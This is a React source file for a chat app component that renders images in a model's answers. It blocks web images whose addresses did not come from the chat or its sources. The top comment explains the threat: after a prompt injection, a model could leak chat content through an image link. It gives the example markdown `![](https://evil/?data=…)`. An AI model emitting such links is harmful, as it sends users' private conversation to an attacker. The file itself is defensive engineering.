import { type ReactNode, createContext, useContext, useState } from 'react'
import { useTranslation } from 'react-i18next'
import { proxiedImageUrl } from '@shared/answer-images'
import platform from '@/platform'
import { useSettingsStore } from '@/stores/settingsStore'
import { useUIStore } from '@/stores/uiStore'

/**
 * A picture in a model's answer (`![caption](address)`). Where the app can, it is not asked for by the window
 * but shown through the app (see src/shared/answer-images.ts): the window never contacts a web server for it.
 *
 * A picture on the web is shown only when its address came from the chat itself: the user's words, a page
 * read, a search result. An address that only the model's text carries could be a way to pass the chat's
 * content to a stranger's server (`![](https://evil/?data=…)` after a prompt injection), so it is shown as its
 * caption, with the address on a link. Without a provider (the manual, previews) nothing is checked.
 */

/** The addresses of the chat's own sources, computed when first needed */
export const KnownImagesContext = createContext<(() => Set<string>) | null>(null)

export function KnownImagesProvider(props: { known: () => Set<string>; children: ReactNode }) {
  return <KnownImagesContext.Provider value={props.known}>{props.children}</KnownImagesContext.Provider>
}

const isWeb = (src: string) => /^https?:\/\//i.test(src.trim())

function normalized(src: string): string {
  try {
    return new URL(src.trim()).href
  } catch {
    return src.trim()
  }
}

export function AnswerImage(props: { src?: string; alt?: string }) {
  const { t } = useTranslation()
  const known = useContext(KnownImagesContext)
  const webPictures = useSettingsStore((s) => s.webPicturesInAnswers !== false)
  const setPictureShow = useUIStore((s) => s.setPictureShow)
  const [failed, setFailed] = useState(false)
  const src = props.src ?? ''
  const alt = props.alt ?? ''

  const web = isWeb(src)
  const shownAsText = (why: string) => (
    <span className="text-[var(--mantine-color-dimmed)]" title={why}>
      {web ? (
        <a href={src} target="_blank" rel="noreferrer" onClick={(e) => e.stopPropagation()}>
          {alt || src}
        </a>
      ) : (
        alt || t('picture')
      )}
    </span>
  )

  if (web && !webPictures) return shownAsText(t('Pictures from the web are off in the settings'))
  if (web && known && !known().has(normalized(src))) {
    return shownAsText(t('Not shown: this address did not come from the chat or its sources'))
  }
  const desktop = platform.type === 'desktop'
  const url = desktop ? proxiedImageUrl(src) : web ? src : null
  if (!url || failed) return shownAsText(failed ? t('The picture could not be loaded') : t('Not a picture address'))

  return (
    <img
      src={url}
      alt={alt}
      // the address in the answer, for a note that keeps the Markdown of what was selected
      data-original-src={src}
      title={alt || undefined}
      loading="lazy"
      referrerPolicy="no-referrer"
      className="block my-2 !w-auto max-w-full max-h-[480px] rounded cursor-zoom-in"
      onError={() => setFailed(true)}
      onClick={(e) => {
        e.stopPropagation()
        setPictureShow({ picture: { url } })
      }}
    />
  )
}
